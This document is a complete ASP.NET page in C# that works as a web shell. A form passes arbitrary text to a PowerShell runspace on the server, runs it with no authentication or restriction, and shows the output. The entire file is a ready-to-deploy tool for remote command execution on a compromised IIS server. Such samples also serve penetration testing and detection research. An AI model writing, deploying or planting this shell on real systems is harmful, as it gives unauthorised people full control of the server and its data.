<%@ Page Language="C#" %>
<%@ Import namespace="System.Diagnostics"%>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Collections.ObjectModel" %>
<%@ Assembly Name="System.Management.Automation, Version=3.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" %>
<%@ Import Namespace="System.Management.Automation" %>
<%@ Import Namespace="System.Management.Automation.Runspaces" %>

<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">

    <script runat="server">

        protected void Page_Load(object sender, EventArgs e)
        {
        }

        protected void btnExecute_Click(object sender, EventArgs e)
        {
            litResponse.Text = Server.HtmlEncode(this.ExecuteCommand(txtCommand.Text));
            responsePanel.Visible = true;
        }
        
        private string ExecuteCommand(string command)
        {
            
            try
            {   
                string output = "";
                InitialSessionState iss = InitialSessionState.CreateDefault();
                using (Runspace rs = RunspaceFactory.CreateRunspace(iss))
                {
                    rs.Open();
                    using (PowerShell ps = PowerShell.Create())
                    {
                        ps.Runspace = rs;            
                        ps.AddScript(command);
                        ps.AddCommand("Out-String");
                        Collection<PSObject> results = ps.Invoke();
                        foreach (var err in ps.Streams.Error)
                        {
                            output += err.ToString() + "\n";
                        }
                        foreach (var result in results)
                        {
                            output += result.ToString() + "\n";
                        }            
                    }
                    rs.Close();   
                    return output;
                }
            }
            catch (Exception ex)
            {
                return ex.ToString();
            }
        }
    </script>  

<html xmlns="http://www.w3.org/1999/xhtml" >
<head id="Head1" runat="server">
    <title>Command</title>
</head>
<body>
    <form id="formCommand" runat="server">
    <div>
        <table>
            <tr>
                <td width="30">Command:</td>
                <td><asp:TextBox ID="txtCommand" runat="server" Width="820px"></asp:TextBox></td>
            </tr>
                <td>&nbsp;</td>
                <td><asp:Button ID="btnExecute" runat="server" OnClick="btnExecute_Click" Text="Execute" /></td>
            </tr>
        </table>
    </div>    
    </form>
    <asp:Panel ID="responsePanel" runat="server" Visible="false">
        <pre><asp:Literal ID="litResponse" runat="server"></asp:Literal></pre>
    </asp:Panel>      
</body>
</html>
